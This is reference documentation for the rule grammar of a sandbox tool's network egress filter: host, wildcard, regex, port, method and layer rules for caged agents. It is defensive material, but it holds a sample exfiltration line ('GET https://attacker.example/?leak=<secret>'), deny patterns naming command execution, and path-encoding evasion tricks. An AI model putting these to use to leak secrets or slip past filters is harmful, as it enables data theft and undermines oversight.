---
description: "The complete grammar of an allow or deny entry: hosts, wildcards, URLs, regexes, ports, methods and layers."
---

# Rule grammar

Under a [filtering posture](modes) (`deny`, `allow`, or `ask`), the `allow` and
`deny` lists hold **rules**. A rule is a compact string classified: once, when the
config is resolved: into one of a few kinds by its syntax. A malformed rule
(including an uncompilable regex) is rejected up front with a warning naming the
list it was in, never silently mis-read at request time.

:::note Where this page sits
The grammar is reference material that lives in the guide on purpose: a rule is read
and written far more often than the `[network]` table around it, and the two halves of
the same subject would be worse apart. The **field** reference, what `[network]`
accepts and how a table composes, is [`network`](../configuration/network); the
**verbs** that print, test and edit these rules are [`sbx net`](../cli/net).
:::

This page is the complete reference for the grammar itself. The one law that governs
everything below:

> **Deny always wins.** A request that matches a `deny` rule is refused, whatever else matches
> it: a `deny` entry carves a hole out of any allow, including a broad `*.domain` or a
> [built-in self-equip](modes#the-built-in-self-equip-set) host. One that matches an `allow`
> rule and no `deny` rule is permitted. One that matches neither gets the posture's default:
> refused under `deny`, permitted under `allow`, parked under `ask`.

Every rule is written the same way whether it goes in an `allow` or a `deny` list;
which list it is in decides what a match *means*. The same grammar also drives a
third list, [`mute`](observability#muting-noisy-refusals-network-mute-selinux-dontaudit), a log filter that hides a *denied* request's line without changing the verdict.

---

## The rule kinds

| Form | Example | Matches |
|---|---|---|
| **exact host** | `api.github.com` | that host only: never a subdomain or lookalike |
| **subdomain wildcard** | `*.nixos.org` | the apex `nixos.org` and any subdomain |
| **IP literal** | `1.2.3.4`, `[2001:db8::1]` | a request whose host is exactly that address |
| **exact URL** | `github.com/orgs` | that host and that exact path |
| **URL subtree** | `github.com/orgs/*` | that path and everything under it |
| **regex** | `re:^https://api\.github\.com/v3/` | the whole reconstructed URL, unanchored |
| **cleartext HTTP** | `http://legacy.example.com` | the same inspected policy, on a *plaintext* connection (port 80) |
| **raw L4 tunnel** | `tcp://ssh.example.com:22` | a byte-spliced (uninspected) stream to host:port |
| **group reference** | `@ci-hosts` | expands to a named [egress group](groups) |

Any of these can carry a leading [`{VERB}` method prefix](#method-scoping), except `tcp://` and a
group reference, whose members carry their own,
and any host-level kind can carry a [`:port` suffix](#ports). The details follow.

---

## Exact host

A bare hostname matches **only that host**: not a subdomain of it, and not a
lookalike:

```toml
allow = ["api.github.com"]
```

`api.github.com` matches `api.github.com` and nothing else. It does **not** match
`github.com`, `sub.api.github.com`, or the classic spoof `api.github.com.evil.com`.
This spoof-safety is by construction, not by escaping: an exact host is compared as
a whole label sequence. Both sides are canonicalized once: lowercased, every trailing
dot stripped (`evil.com.` reads as `evil.com`), IPs normalized to one textual form.

A bare host is an **inspected L7** rule on **port 443** (see [ports](#ports) and
[L7 vs L4](#raw-l4-splice-tcp)). Writing `https://api.github.com` means exactly the same
thing, the `https://` scheme only selects the L7 layer and the 443 default, which a
bare host already has.

A rule spells a host as a hostname: letters, digits, `-` and `.`. A request may also name one with a
`_` (`my_bucket.example.com`), which no exact host matches. A `*.example.com` covers it, and so
does a [pattern](#regex) for it alone, which is what sbx offers and saves for such a host:

```toml
allow = ['re:^https://my_bucket\.example\.com/']
```

Neither names the host exactly, so neither opens it at a private address (see the [SSRF
guard](architecture#the-ssrf-guard)). In the clear, only a wildcard reaches it
(`http://*.example.com`).

## Subdomain wildcard

`*.domain` matches the apex domain **and** any subdomain:

```toml
allow = ["*.nixos.org"]   # nixos.org, cache.nixos.org, channels.nixos.org, …
```

The wildcard is bounded and suffix-spoof-safe: `*.nixos.org` matches
`evil.nixos.org` (a real subdomain) but never `nixos.org.evil.com`. There is no
unbounded `*`, a bare `*` host is **rejected** (see [no catch-all](#no-catch-all)).

A `*.domain` wildcard cannot carry a path (its host is not one concrete name); for a
path rule on a wildcard host, use a [`re:` regex](#regex).

## IP literal

A literal IP matches a request whose host is **exactly that address**: not a name
that resolves to it:

```toml
allow = ["1.2.3.4", "[2001:db8::1]"]
```

IPv4 is written bare. IPv6 is written **bracketed** when it carries a port
(`[::1]:8443`, `[2001:db8::1]:*`) and may be bare when it does not (`::1`).

Over HTTPS, a rule on an address serves only a client that sends its request in [absolute
form](architecture#requests-that-arrive-without-a-connect). A `CONNECT` to an address, which is
what `curl` and most clients send, is refused `ip-literal` before any rule is read: a bare address
carries no name to mint a certificate for. Name the host instead, or write
`tcp://1.2.3.4:443`, which opens the address raw and inspects nothing. An `http://1.2.3.4` rule is
not concerned.

An IP
literal is normalized once on both sides, so every spelling of the same address
(`::1` and `0:0:0:0:0:0:0:1`) compares equal: a `deny [::1]/secret` cannot be
dodged by writing the long form. The shorthand spellings a resolver also reads as an
address (`0x01020304`, `16909060`, `1.2.772`) are not taken as names either: a request
naming a host whose last label is a number is refused `400 bad-request`, so a
`deny 1.2.3.4` cannot be dodged that way. Nor can it by an IPv6 address that carries the
IPv4 (`::ffff:1.2.3.4`, NAT64 `64:ff9b::102:304`, 6to4 `2002:102:304::`, Teredo): a
request naming one is refused the same way, and names the IPv4 as an IPv4.

A **rule** written in one of those spellings could match no request, so it is refused
where it is written, with the spelling to use instead (`write 1.2.3.4`, or a dotted
IPv4 in place of a number): a config `allow` list drops it with a warning, a `deny` list
stops the launch on it, `sbx net allow` and `sbx net deny` refuse it, and a task whose
`network` carries one is ignored, as a task is for any malformed `network` entry. A
`deny 0x01020304` would otherwise read as a protection for `1.2.3.4` and refuse nothing.

Note the proxy resolves DNS host-side and never connects to a private or internal
address for an *unnamed* host: see the [SSRF guard](architecture#the-ssrf-guard).
An IP-literal *rule* naming an exact internal host is the deliberate exception.

## Exact URL and subtrees

A `/` in a rule makes it a `host[:port]/path` URL rule. By default it matches the
path **exactly**:

```toml
allow = ["git.example.com/orgs/acme"]   # /orgs/acme only, not /orgs/acme/teams
```

A trailing `/*` matches the path **and its whole subtree**, segment-aware:

```toml
allow = ["git.example.com/orgs/acme/*"]  # /orgs/acme and everything under it…
                                         # …but NOT /orgs/acme-corp (segment boundary)
```

The URL host must be **concrete** (an exact host or an IP): a `*.domain` with a
path is not expressible here; use `re:` for that.

`*` means the subtree **only** at the end. Anywhere else it is refused rather than
read as a literal segment:

```toml
deny = ["api.test/*/secrets"]      # refused: `*` is not a path pattern
deny = ["re:^https://api\\.test/[^/]+/secrets$"]   # this is how to write it
```

That rule looks like it closes the secrets page of every organisation, and as a
literal segment it would have closed nothing at all, silently. A rule that cannot
mean what it says is an error you are shown, the same way a wildcard host, an
invalid port, an unsupported scheme, a query string, a `#fragment` and a segment's
`;parameters` are.

Those last three share one reason. Before a path rule is matched, the matcher cuts a
query, a fragment and `;parameters` off the request path (see [path
canonicalization](#path-canonicalization)) and off the rule's own path with them, so
a rule carrying one matches the bare path while reading as something narrower. A
`re:` rule is matched against the request URL with those parts still attached (and
against the canonical rebuild as well, see [Regex](#regex)), which is why the regex
below can name what a path rule cannot:

```toml
allow = ["files.test/app;jsessionid"]   # refused: the parameters are not matched
deny  = ["api.test/docs#intro"]         # refused: the fragment is not matched
allow = ["re:^https://files\\.test/app;jsessionid=[0-9A-F]+$"]   # this is how to write it
```

A refused entry never becomes a rule. `sbx net allow|deny|mute` and `sbx config set
network.allow` reject it before writing anything, and one written by hand straight
into a config file is dropped at load with a warning naming the list it was in. From a
`deny` list, where leaving it out would open what it closed, the launch stops on it.

### Path canonicalization

The in-cage agent controls the raw request, so a naive string match on the path
would be trivial to evade. Every request path is **canonicalized once** before it is
matched against a path rule (a `re:` pattern is tested against the URL as it arrived
*and* against the canonical rebuild, see [Regex](#regex)):

- the query string and the fragment dropped;
- percent-decoded (a single level: `%2f` → `/`, but a double-encoded `%252f` stays
  literal, matching a server that decodes once);
- each segment's `;parameters` dropped;
- `.`/`..` segments resolved.

So `deny github.com/secret` also catches `/secret?x=1`, `/secret/`, `/%73ecret`,
`/foo/../secret`, `/secret#frag`, and `/secret;jsessionid=abc`: all the same resource.
That last one is why parameters are dropped, since a servlet container serves it as
`/secret` while the raw spelling matched nothing. A *different* sub-resource
(`/secret/sub`) is a deliberate carve-in: write `/secret/*` to include the subtree.
Those spellings belong to the request side only: a *rule* that carries a fragment or
`;parameters` of its own is [refused](#exact-url-and-subtrees), because this same cut
would leave it matching the bare path.

The parameters are cut **after** decoding, so an encoded `%3B` counts as the delimiter it
decodes to. That is deliberate and it cuts one way: a rule may cover one spelling more
than a strict reading would give it, and no spelling a server folds back onto a denied
path escapes the deny. The fragment is cut **before** decoding, at a raw `#`: an encoded
`%23` is a character of the path, as the server reads it, because cutting there would take
the rest of the path with it (`/x%23/../secret` would read as `/x`, outside a deny of
`/secret`, while the server serves `/secret`). A *rule* written with `%3B` or `%2F` in
its own path is refused like the delimiter written in clear, and so is a segment that
only decodes to `.` or `..` (`/a/%2e%2e/b`), because the same decoding would make it
match a path other than the one it reads as. A rule written with `%23` is refused too: a
path rule takes no `#`, raw or encoded, and a path that holds one is named with `re:`. Dots written plainly say
what they do and are resolved as written. An `allow` path that does not decode to text
(`/a%FF`, a lone `%C3`, a literal U+FFFD) is refused too: a request path is compared as
text, every byte that is not UTF-8 reading as U+FFFD, so such a rule would also admit
every other such byte in its place. A `deny` entry keeps it, since what that wider match
reaches is what it closes; a net group's member is read as an `allow`, because the group
may be expanded into either list.
For a query-specific or otherwise arbitrary pattern, use `re:` (which is decoded but
**not** `.`/`..`-resolved: see below).

## Regex

`re:<pattern>` matches the request's **whole reconstructed URL**, `https://<host>[:<port>]<path>` (the port shown only when it is not 443, the path
percent-decoded and including any query string):

```toml
allow = ["re:^https://api\\.github\\.com/v3/(repos|orgs)/"]
```

The engine is the [`regex` crate](https://docs.rs/regex): linear-time, with no
catastrophic backtracking (ReDoS-immune), which matters in a security filter. The
pattern is matched **unanchored**, so *you own the anchoring and escaping*: an
unanchored `api\.github\.com` would also match `evil.com/?x=api.github.com`. For
pinning a host, prefer the exact `Host`/`Subdomain` kinds, which cannot be fumbled;
reach for `re:` when you genuinely need a query- or path-shaped match a structured
rule cannot express.

Five `re:` caveats:

- **It is matched twice: against the request as sent, and against its canonical form.**
  A match on either is a match. The request as sent is decoded, with its query attached
  and its `.`/`..` left as written (the HTTP/1.1 planes relay the request line as the
  client wrote it, and refuse `400 bad-request` one that carries a raw `#`, a fragment
  being no part of a request; [`sbx test net`](../cli/test) tests a URL without its
  fragment, as a client sends it); a target that does not start with `/` is read
  under the root, so the URL always names the request's own host. The canonical form is
  the one a path rule sees, with `.`/`..` resolved and the query and fragment removed.
  So a deny like `re:…/secret$` now catches `/foo/../secret` and `/secret?x=1`, and a
  pattern naming a query still fires on the form that has one. A **deny** is matched a third
  time, against the canonical form with its query left on, so one that names a path and a
  query (`re:…/exec\?(.*&)?cmd=rm`) catches `/./exec?cmd=rm` as well. The cost is on the other
  side: an **allow** written as a regex is also matched twice, so it admits a little more
  than one form alone would. When a rule must be exact about a path, write a structured
  URL rule, which is canonical by construction; `re:` names a family.
- **`.` matches a line break as well.** The URL is decoded before it is matched, so an
  encoded `%0a` is a line break in it, and `.*` runs past it. Write `[^\n]` for a pattern
  that must stop there.
- Because the reconstructed URL omits the port when it is 443, a pattern that tries
  to match `:443` explicitly (`re:…:443/…`) will never fire.
- **An empty pattern matches everything.** A bare `re:` is not "a regex that matches
  nothing" and not a typo the parser will catch: it is exactly `re:.*`, an
  [allow-everything rule](#the-catch-all-spellings). So are `re:.` and
  `re:^https://`, since the matcher only ever sees URLs of that shape. `sbx net rules`
  labels such a rule (see below), so a slip is visible rather than silent.
- **A project's `.sbx.toml` holds at most 100 patterns**, its `re:` rules and its tasks' parameters
  together, and they have a size they may not pass: `\w{100}` three times does. A file past either bound is
  [not read](../concepts/trust#the-safety-gate). Your own config, profiles and bundles are not bound.

A `re:` rule is never scheme-split (its pattern may itself contain `://`) and is
always inspected L7. A leading `{` in a `re:` body is part of the regex (a `{n,m}`
quantifier), not a method prefix: the method prefix, if any, sits *before* `re:`.
A pattern anchored on a text the tested URL cannot begin with is refused: the URL is
always rebuilt as `https://…`, so `^http://`, `^tcp://`, `^ws://`, their spellings
with a flag, a group or another case (`(?i)^http://`, `^(http://)`, `^HTTP://`), and a
pattern anchored on the host (`^api\.example\.com`) could never match. Anchor on
`^https://`, or leave the pattern unanchored. Only a head that can be read for certain
is judged: a pattern with an alternation, or one that may skip the group its head sits
in, is taken as written.

---

## Ports

Each **host-level** kind (exact host, subdomain, IP, and the host of a URL rule)
carries a port set. A bare entry defaults to the **HTTPS port `{443}`**: least
privilege, so `allow github.com` cannot be CONNECT-tunnelled to port 22. Widen it
with a `:` suffix:

| Suffix | Admits |
|---|---|
| *(none)* | `{443}` only |
| `:80` | port 80 only |
| `:80,443,8443` | those three ports |
| `:8000-8100` | the inclusive range |
| `:80,8000-8100` | a mix of ports and ranges |
| `:*` | any port |

```toml
allow = [
  "github.com",             # 443
  "cache.example.com:80",   # 80 only
  "internal:8000-8100",     # a range
  "1.2.3.4:80,443",         # an IP on two ports
  "[::1]:8443",             # a bracketed IPv6 with a port
  "registry.example.com:*", # any port
]
```

Ports are `1..=65535` (port 0 is rejected); a range needs `lo <= hi`. A request
naming port 0, by CONNECT or as an absolute-form URL, is refused `400 bad-request`,
so `:*` never admits it. A URL rule carries the same port set on its host:
`github.com:443/orgs`, `example.com:*/admin`, `[::1]:8080/admin`.

---

## Method scoping

Any **L7** rule may carry a leading `{VERB,VERB,...}` prefix (uppercase verbs) that
scopes it to those HTTP methods only:

```toml
allow = [
  "{GET,HEAD} docs.example.com",   # reads only to this host
  "{POST} api.example.com/submit", # POST to this exact path only
  "{*} github.com",                # explicitly all verbs
]
```

- A rule with **no** prefix applies to every verb, *unless* it is an app's unscoped
  allow rule, which a per-app [`default_methods`](modes#default_methods-apps-only)
  may narrow to a read-only set at resolution.
- `{*}` means **all HTTP verbs, on purpose** (never a WebSocket upgrade): it is never rewritten by `default_methods`,
  so it is how you opt a host back out to every verb under a read-by-default app.
- `{WS}` is the WebSocket-upgrade pseudo-verb the proxy checks for an `Upgrade: websocket`
  handshake: neither a bare rule nor `{*}` opens a WebSocket, only a rule that names `WS`
  explicitly (`{WS}` or `{GET,WS}` / `{*,WS}` for verbs plus the upgrade). Nor does `{WS}`
  grant a `GET`: a handshake the server answers without opening a WebSocket was an ordinary
  `GET`, and [the answer is refused](architecture) where no rule admits one. On a `deny`
  rule the asymmetry does not apply: a deny `*` covers every verb, WebSocket included,
  since narrowing a deny would weaken it.
- `{GET,HEAD}` etc. is an explicit, fixed set (sorted and de-duplicated so equal
  specs compare and display identically).

The leading `{` is an unambiguous sentinel, no rule kind starts with one, so it
never collides with the `{n,m}` quantifiers a `re:` body may contain (those sit
after `re:`).

A method constraint bounds what an agent can drive an upstream's API to do, per that
upstream's verb semantics (`{GET,HEAD} host` permits reads, forbids writes). It is
**not** raw-exfiltration protection: a GET URL's query string still carries data
out. The real confidentiality control is the allowlist itself plus
[secret redaction](../secrets/redaction).

A `tcp://` (L4) rule carries **no** method prefix (a raw stream has no HTTP): a
prefix on one is a config error.

---

## Layers: inspected-over-TLS (default), cleartext (`http://`), raw (`tcp://`)

A rule's scheme selects the **enforcement path**. There are three:

| Scheme | Layer | Transport | Default port | Controls |
|---|---|---|---|---|
| bare / `https://` | inspected over TLS (the default) | encrypted (MITM) | 443 | full host / port / path / method / regex / redaction / anti-fronting |
| `http://` | inspected cleartext | **plaintext** | 80 | the same HTTP policy, minus credential injection: no TLS to terminate |
| `tcp://` | raw L4 splice | opaque bytes | none (required) | host:port + the SSRF guard only |

By default a rule is **inspected over TLS**: the proxy man-in-the-middles the TLS and
enforces the full host / port / path / method / regex / redaction / anti-fronting
policy. This is the right layer for HTTPS APIs, which is almost everything.

A `https://` rule covers that host whichever way the tool reaches the proxy: the usual
`CONNECT` tunnel, or the [absolute-form request some clients send
instead](architecture#requests-that-arrive-without-a-connect). Both are decided by the same
rules, behind the same guards and a validated TLS connection to the upstream; you never
write a second rule for the second shape. Two cases differ: an [IP literal](#ip-literal), which a
`CONNECT` cannot reach, and a WebSocket, which only a `CONNECT` opens: sent in absolute form its
handshake is forwarded as an ordinary `GET`, so the rule has to admit that verb too.

### Cleartext HTTP (`http://`)

Some tools still speak **plain HTTP** to a host that has no HTTPS endpoint. An
`http://host` rule permits exactly that: the *same* inspected HTTP policy (host,
port, path, method, the outbound-secret tripwire, the SSRF guard), but on a
plaintext connection:

```toml
[network]
mode  = "deny"
allow = [
  "http://legacy.example.com",         # plaintext, port 80
  "http://mirror.internal:8080/pkgs/*", # a path subtree, cleartext, on 8080
]
```

Key properties:

- It is **strictly opt-in**, exactly like a raw splice: only an explicit `http://`
  allow opens the clear. A bare or `https://` allow rule for the same host does
  **not**, `allow = ["legacy.example.com"]` permits HTTPS on 443, never HTTP on 80.
  The default posture (`deny`/`allow`/`ask`) never opens cleartext on its own. Under
  `ask`, an unmatched cleartext request is denied outright, never parked: opening
  cleartext is a deliberate config act, not a live decision.
- It defaults to **port 80** (override with `:port`) and keeps the full HTTP
  vocabulary: a `{VERB}` method prefix and a `/path` both work, unlike `tcp://`. `{WS}` is the
  exception: no WebSocket opens over cleartext, where a handshake is judged and sent as the
  `GET` it is. Reach a `ws://` service through a `tcp://host:port` rule.
- A credential is **never** injected into a cleartext request (a bearer must not
  travel in the clear), so a `[secret]` `to` host must be inspected-over-TLS: the
  secret-target validator rejects an `http://` destination.
- What it costs versus the default, beside that, is **transport confidentiality**: the
  bytes are unencrypted on the wire. A credential the cage sends for itself goes out the
  same way: the request is not refused, and [`sbx net logs`](../cli/net#sbx-net-logs)
  says so in a `!` line under it, for each request that carries one in a [header `sbx`
  watches](../secrets/redaction#credentials-the-cage-obtained-for-itself). A credential
  in a cookie or in the body is not told. The empty-netns + allowlist boundary is
  unchanged: only the named host on its named port is reachable.

Prefer `https://` wherever the host offers it; reach for `http://` only for a host
that genuinely has no TLS.

### Raw L4 splice (`tcp://`)

A `tcp://host:port` rule is a **raw L4 splice**: the proxy copies the TCP byte
stream verbatim, without terminating TLS or inspecting it, for a non-HTTP protocol
such as SSH or a database wire protocol:

```toml
allow = [
  "tcp://ssh.example.com:22",   # a raw SSH tunnel
  "tcp://db.internal:5432",     # a database connection
  "tcp://host:*",               # every port on this host, raw
]
```

Inside the cage, a `tcp://` rule also gets **its own loopback address and a listener on each port it
names**, with `/etc/hosts` resolving the host to that address. That is what lets a non-HTTP client, which cannot speak to a `CONNECT` proxy: connect the way it always would (`psql -h db.internal -p
5432`). Only a declared destination gets one, so an undeclared port on an allowed host is a refused
connection and an undeclared host does not resolve at all; and the request that leaves still carries
the host name, so the verdict is made on what you wrote. A rule naming no single host
(`tcp://*.corp:5432`) or no single port (`:*`, a range), a non-loopback IP literal and a host in the
cage's own `sbx-*` space get no listener: reported at launch, since the rule still governs the
proxy and only the convenience is missing.

A **port below 1024** gets no listener either, for a reason that cannot be worked around: binding
one needs `CAP_NET_BIND_SERVICE` and the cage holds no capability at all. That covers ssh, and for
ssh sbx writes the way through itself. A `tcp://<host>:<port below 1024>` rule puts a `ProxyCommand`
for that host in the cage's system-wide `/etc/ssh/ssh_config`, pointing at the cage's own `CONNECT`
proxy, so the ordinary command works as written:

```bash
ssh git@github.com      # and `git push`, `git clone git@…`, `scp`, `rsync -e ssh`
```

sbx says so at launch, because the same is *not* true of a non-ssh client on such a port: it has to
ask for the `CONNECT` itself:

```
sbx: note: tcp://github.com:22 is a privileged port, which the cage cannot listen on — ssh reaches
     it through the cage's CONNECT proxy (wired in /etc/ssh/ssh_config); another client has to ask
     for that CONNECT itself
```

```bash
socat - PROXY:127.0.0.1:%h:%p,proxyport=18043      # what that ask looks like
```

The generated file is read-only and holds nothing but a `Host` block per declared destination. It is
the **system-wide** config, the last file ssh reads, so a `~/.ssh/config` of your own inside the cage
overrides it (measured, both ways). It changes nothing about what is reachable: the rule the proxy
enforces is the fence, and an undeclared host or port is refused whether or not a client finds this
file.

See [`[ssh_agent]`](../configuration/ssh-agent), which is the other half of git-over-ssh.

`tcp://localhost:<port>` is a special case worth naming, because it is the rule a developer writes
for a service on their own machine. The cage's `localhost` is its own loopback: a different machine, so the listener is placed **there**, on the port declared, and the connection it forwards goes to
the host's `localhost`. `-h localhost -p 5432` therefore reaches the service you meant; every other
port on the cage's loopback is untouched, and still belongs to whatever the cage itself runs. The one
port that cannot be given is `18043`, where the cage's own proxy listens: `tcp://localhost:18043`
(or `tcp://127.0.0.1:18043`) gets no listener, and the launch says so.

The mirror image is worth naming, because it is the one place an allowed rule carries nothing: an
**inspected** rule for such a host (`http://localhost:11434`, `https://127.0.0.1:8443`, or the bare
form) is permitted by the policy and taken by no client. The cage sets
`no_proxy=localhost,127.0.0.1,::1` so an agent's own in-cage service stays intra-cage, and only a
`tcp://` rule earns a listener, so the request goes to the cage's own loopback and finds nothing
there. Both surfaces say so rather than letting you conclude your loopback is out of reach:

```
sbx: warning: `http://localhost:11434` allows a host the cage reaches through no client: localhost,
     127.0.0.1, ::1 are exempt from the cage's proxy (`no_proxy`, so the agent's own in-cage
     services stay intra-cage), and only a `tcp://` rule gets an in-cage listener — declare
     `tcp://<host>:<port>` to reach the service on YOUR loopback
```

```bash
sbx test net http://localhost:11434
# ALLOWED  http://localhost:11434
#   by allow rule: http://localhost:11434
#   note: the proxy would allow this, but nothing in the cage asks it …
```

Write the `tcp://` rule instead. The proxy itself is willing: a client forced onto it
(`curl --noproxy "" --proxy http://127.0.0.1:18043 http://localhost:11434`) reaches the host's
service and is inspected normally. Nothing routes to it by default, which is what the report says.

Key properties of a raw splice:

- It **must name a port** (`tcp://host:22`): a raw splice names the port it opens.
  `tcp://host:*` opens every port. There is no default port and no path.
- It is **strictly opt-in**: only an explicit `tcp://` allow enables a splice for
  that host:port. A host with no `tcp://` rule is always inspected.
- Its only controls are the host:port match and the [SSRF guard](architecture#the-ssrf-guard):
  there is no path, no method, no Host/SNI anti-fronting.
- An **exact host** carrying both an inspected rule and a `tcp://` rule with overlapping
  ports is warned about at load when both stand in the baseline `[network]` (a config warning,
  never enforcement): the layer split decides, but the overlap is usually a mistake. A `deny`
  that names no path is not one: it suppresses the splice. The rules
  of an app's own `[network]`, of a bundle and of a one-shot override are not checked, and
  `*.domain` and `re:` hosts are never flagged, since their overlap is not decidable.
- The [credential machinery is bypassed](../secrets/injection) wholesale on a
  spliced host, there is no request head to inspect, so a `[secret]` injection, the
  response redaction, and the outbound-secret tripwire are all inert for a
  `tcp://`-allowed host:port. For this reason a host must **not** be both a
  credential target and a raw-splice target (the secret-target validator rejects a
  `tcp://` destination).

Because a splice is uninspected, an L7 *path* deny on a host that *also* carries a
`tcp://` allow cannot apply: raw has no HTTP to match. To suppress a splice, use a
**host-level** deny: `deny evil.com:*` (or a port-agnostic `re:^https://evil\.com`) sends
the connection to the inspected path instead, where it is refused. A deny of some methods
of the host, `deny {POST} evil.com`, suppresses it too, for every method: which one a raw
stream carries is not known, so the inspected path decides. `udp://` is not supported; any
other scheme in a rule is rejected with a pointer.

A **deny wins across layers**: a host-level deny (`deny evil.com:80`, or a
port-agnostic `deny evil.com:*`) suppresses a matching `http://` allow, just as it
suppresses a `tcp://` splice. As with a splice, a deny scoped to the wrong port does not
block a host outright: a bare `deny evil.com` (port 443) does not stop
`http://evil.com` (port 80); name the port or use `:*`.

**A deny that names a scheme names a plane.** `deny tcp://evil.com:443` is about the raw
splice and `deny http://evil.com:443` about the cleartext path; neither decides an
inspected HTTPS request, which is the default plane. That direction is one-way: the
splice and the cleartext plane are opt-in, so each only ever opens on a rule that names
it, and a deny arriving from another layer can shut one but never open one. The
inspected plane is where every request goes by default, and scoping its denies is what
stops a rule about raw TCP from quietly governing every HTTPS request to that host. So
if what you mean is "not this host, by any route", write the host-level form and leave
the scheme off: that is the spelling with no plane to be scoped to.

---

## No catch-all

There is deliberately **no** `*` rule. A bare `*` in any port form (`*`, `*:*`,
`*:80`, `*/path`) is **rejected**, in an `allow` list, in a `deny` list, in a `mute`
list, and as an `sbx test net` target. Widening or narrowing a whole posture is what
[`mode`](modes) is for, and a rule that quietly did it would make the mode unreadable.

The bounded `*.domain` subdomain wildcard is unaffected (its host is `*.domain`, not
`*`).

Each list is pointed at the way out **its own author** was reaching for:

| where you wrote `*` | what it was reaching for | what the error says |
|---|---|---|
| `allow` | let everything through | `mode = "shared"` (no proxy), or `mode = "allow"` to stay proxied |
| `deny` | let nothing through | `mode = "none"`, or `mode = "deny"` with the hosts you want in `allow` |
| `mute` | silence every refusal | name the noisy hosts, or write `re:.*` |
| `sbx test net *` | (nothing: a target is not a rule) | test one concrete host or URL |

### It is a guardrail, not a boundary

The check is **syntactic**: it matches the host `*`, nothing else. A regex that
matches everything is accepted, and it really does open every host:

```toml
allow = ["re:.*"]     # accepted, and equivalent in reach to the rejected `*`
```

That is not a hole being papered over, it is the line the check draws: opening or
closing everything stays an **explicit, legible act**, spelled where a reader of the
config looks for it. A `re:.*` is that act written out; `*` slipped into a long allow
list is the same reach with none of the visibility. What actually bounds a catch-all
allow rule is elsewhere and unaffected by any of this: cleartext stays opt-in, a raw
`tcp://` splice stays opt-in, and the [SSRF guard](architecture#the-ssrf-guard) still
demands a rule naming the exact host. See [opening the network
wide](modes#opening-the-network-wide) for what each spelling really buys.

### The catch-all spellings

`re:.*` is not the only one, and the others are easier to write by accident:

| rule | reach | why |
|---|---|---|
| `re:.*` | every host | the explicit catch-all |
| `re:` | every host | **an empty pattern matches every string**: a bare `re:` *is* `re:.*` |
| `re:.` | every host | one arbitrary character, which every URL has |
| `re:^https://` | every host | every URL the matcher sees starts with it |
| `{GET} re:.*` | every host, for GET | the method prefix narrows the verb, never the host |

Because the reach is in the *pattern* and not in the text you read,
[`sbx net rules`](../cli/net#sbx-net-rules), `sbx test net` and the review of
[`sbx trust`](../cli/trust) **label it**. `sbx config show` prints the rule as it is written.

```console
$ sbx net rules
  allow re:.*  (config, matches every host)

$ sbx test net https://anything.example.test
ALLOWED  https://anything.example.test
  by allow rule: re:.*
  note: that rule matches every host — this URL is not what makes it pass
```

A group that holds such a rule carries the label on its folded `@<group>` row, since that row
shows no pattern at all; `--expand` then shows which member it is.

The label is decided by asking the pattern itself, not by recognising `.*`: a rule is
tested against sentinel URLs sharing no host, port, or path, and one that admits them
all admits anything. It never changes a verdict: a catch-all rule is legitimate, it
is just the one rule whose text does not show what it does.

---

## Groups

An entry that starts with `@` is a **group reference**: it expands to the entries
of a named [egress group](groups), a file of its own under `net-groups/` beside the global
config:

```toml
allow = ["@ci-hosts", "api.anthropic.com"]
```

A `@` only counts as a reference at the *start* of an entry: a `@` inside a URL
path (`host/@user`) or a `re:` pattern is a literal part of the rule. An **undefined**
group reference is dropped from an `allow` list with a warning; in a `deny` list, where
leaving it out would lose a carve-out, it stops the launch. See [Egress groups](groups).

## Reserving a destination for named programs

An `allow` entry opens a destination to every program in the cage. The same entry written as
a [`[network.reserve]`](../configuration/network#destinations-reserved-for-named-programs-reserve) key
opens it only to the programs its `by` list names, and refuses it to any other, even where a
wider `allow` entry covers it:

```toml
[network.reserve."git.example.com"]
by = ["git-remote-http"]           # the program git runs to speak HTTPS
```

A reserved entry names hosts and ports only (no path, no `re:`), since it is decided on every
layer, the raw splice included.

---

## Worked examples

**An agent that talks to one provider and nothing else** (plus the always-on
self-equip set):

```toml
[network]
mode  = "deny"
allow = ["{*} api.anthropic.com"]
```

The `{*}` matters when the agent runs as an app, which
[reads by default](modes#default_methods-apps-only): a model call is a `POST`.

**The GitHub API, read anywhere and written on one path:**

```toml
[network]
mode  = "deny"
allow = ["{POST} api.github.com/repos/acme/proj/issues"]
```

No rule is needed for the reads: `github.com` and `api.github.com` are in the
[built-in set](modes#the-built-in-self-equip-set). A `{GET}` rule on a path of theirs would not
narrow them either, and a [credential](../configuration/secret) declared for the host goes with
every read of it. What must stay closed there takes a `deny`.

**Broad access with a telemetry host blocked and a secret path fenced off:**

```toml
[network]
mode = "allow"
deny = [
  "telemetry.example.com",     # host-level block
  "api.example.com/admin/*",   # a path subtree, even though the host is allowed
]
```

**An allow with a narrow deny carve-out (deny wins):**

```toml
[network]
mode  = "deny"
allow = ["*.nixos.org"]        # the whole nixos.org tree…
deny  = ["evil.nixos.org"]     # …except this one subdomain
```

**Read-only to the whole internet, GET anywhere, but no writes** (weigh the risk
below before reaching for this):

```toml
[network]
mode  = "deny"
allow = ["{GET,HEAD} re:.*"]
```

Keep `mode = "deny"`: it is deny-by-default, so restricting the verbs is a matter of
opening the hosts with a single read-only rule. `re:.*` matches every URL, so it
opens every host, but only for `{GET,HEAD}`. A `POST`/`PUT`/`DELETE`, a WebSocket
(which needs an explicit [`{WS}`](#method-scoping)), and a raw [`tcp://`](#raw-l4-splice-tcp)
splice are all still refused, and the [SSRF guard](architecture#the-ssrf-guard)
still blocks private, loopback, and metadata addresses: a `re:` rule never names an
exact host, so it grants no internal-address exception.

> **The risk this does not close: read before you use it.** It bounds the *method*,
> not the *destination*. A GET carries arbitrary data in its path and query string, so
> an agent can still exfiltrate to any public host: `GET https://attacker.example/?leak=<secret>`
> is a plain GET and passes. So this posture is **not** a confidentiality boundary: it
> only forbids body uploads and mutating verbs. For an agent you do not trust (the
> [Mode-B default](../reference/glossary)), the real control is a **host
> allowlist**: name the hosts the tool legitimately needs, never `re:.*`. Reach for
> GET-anywhere only for a tool you already trust with your data and merely want to hold
> to read-only semantics: e.g. a documentation or research reader that browses widely
> but must not write.

That example is already **HTTPS-only** by construction: a `re:` rule is enforced on
the inspected-over-TLS layer, and cleartext HTTP is [strictly opt-in](#cleartext-http-http)
per host (it takes an explicit `http://` rule), so `{GET,HEAD} re:.*` never permits
plaintext. To make the intent explicit in the rule text, anchor the pattern to the
scheme, equivalent, since the [canonical URL](#regex) a `re:` rule matches always
begins `https://`:

```toml
[network]
mode  = "deny"
